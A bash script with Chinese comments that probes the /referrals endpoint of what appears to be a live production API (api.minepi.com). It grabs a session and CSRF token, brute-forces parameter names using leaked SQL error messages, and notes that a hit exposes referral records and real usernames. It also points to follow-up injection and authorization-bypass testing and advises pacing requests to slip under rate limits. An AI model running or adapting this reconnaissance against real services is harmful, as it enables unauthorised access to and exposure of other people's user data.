#!/usr/bin/env bash
# 1) 拿匿名会话 + CSRF（Rails protect_from_forgery 默认需要）
BASE="https://api.minepi.com"
CT=$(curl -s -k -c /tmp/ck.txt "$BASE/" | grep -o 'name="csrf-token" content="[^"]*"' | sed 's/.*content="//;s/"//')

# 2) 逐个试参数名，观察错误体里是 `slug` IS NULL 还是 `slug` = ?
for p in slug app_slug application_slug app_name app; do
  echo "== $p"
  curl -s -k -b /tmp/ck.txt -H "X-Csrf-Token: $CT" \
       -H "Content-Type: application/x-www-form-urlencoded" \
       --max-time 20 -d "$p=pi" "$BASE/referrals" | head -c 400
  echo; sleep 2
done
# 期望：
#  参数名不对 -> {"error":"Couldn't find App with [WHERE `apps`.`disabled` = ? AND `apps`.`slug` IS NULL]"}
#  参数名命中 -> HTTP 200，返回业务 JSON（本例返回 referral 记录 + 真实用户名 + app 配置）

# 3) 若报错体形如 `x` = ?，说明已进入绑定参数分支；可与后续注入/越权测试配合
# 4) 注意频率：此类遗留服务常见 Rack::Attack 限流，>40 请求/分钟会 SSL EOF / 连接重置，建议 ≥3s/请求